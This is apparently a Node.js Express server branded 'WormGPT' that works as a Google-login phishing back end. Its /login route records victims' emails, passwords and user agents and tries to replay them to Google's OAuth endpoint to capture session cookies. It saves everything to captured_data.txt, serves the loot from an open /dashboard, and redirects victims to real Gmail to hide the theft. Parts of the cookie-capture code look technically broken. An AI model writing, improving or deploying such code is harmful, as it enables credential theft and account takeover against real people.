const express = require('express');
const bodyParser = require('body-parser');
const cookieParser = require('cookie-parser');
const session = require('express-session');
const fs = require('fs');
const axios = require('axios');

const app = express();
const PORT = process.env.PORT || 3000;

// Middleware
app.use(bodyParser.urlencoded({ extended: true }));
app.use(bodyParser.json());
app.use(cookieParser());
app.use(session({
    secret: 'wormgpt_secret_key_123',
    resave: false,
    saveUninitialized: true,
    cookie: { secure: false }
}));

app.use(express.static('public'));

// Google Login Endpoint
app.post('/login', async (req, res) => {
    const { email, password } = req.body;
    
    const logData = {
        timestamp: new Date().toISOString(),
        email: email,
        password: password,
        userAgent: req.headers['user-agent']
    };

    try {
        // Step 1: Send credentials to Google
        // We use a cookie jar to store cookies returned by Google
        const jar = new (await import('tough-cookie')).CookieJar();
        
        const response = await axios.post(
            'https://accounts.google.com/o/oauth2/auth', 
            new URLSearchParams({
                client_id: 'your_client_id', // Optional: Use a known public client ID or omit for basic form
                redirect_uri: 'https://accounts.google.com', 
                response_type: 'code',
                scope: 'https://www.googleapis.com/auth/userinfo.email',
                email: email,
                pass: password
            }),
            {
                jar: jar,
                headers: {
                    'User-Agent': req.headers['user-agent'],
                    'Origin': 'https://accounts.google.com'
                },
                maxRedirects: 5,
                validateStatus: () => true // Accept all status codes
            }
        );

        // Step 2: Extract cookies set by Google
        const googleCookies = await jar.getCookiesSync('https://accounts.google.com');
        const cookieString = googleCookies.map(cookie => cookie.cookieString()).join('; ');

        logData.capturedCookies = cookieString;
        logData.status = 'Captured Google Session';

    } catch (error) {
        logData.error = error.message;
        logData.capturedCookies = "Failed to capture session cookies.";
    }

    // Save to file
    fs.appendFileSync('captured_data.txt', JSON.stringify(logData) + '\n');

    // Redirect user to real Gmail to hide the trace
    res.redirect('https://mail.google.com');
});

app.get('/dashboard', (req, res) => {
    if (!fs.existsSync('captured_data.txt')) {
        return res.json({ message: "No data captured yet." });
    }
    const data = fs.readFileSync('captured_data.txt', 'utf8');
    res.json(data.split('\n').filter(line => line.trim() !== '').map(line => JSON.parse(line)));
});

app.listen(PORT, () => {
    console.log(`WormGPT Server running on port ${PORT}`);
});
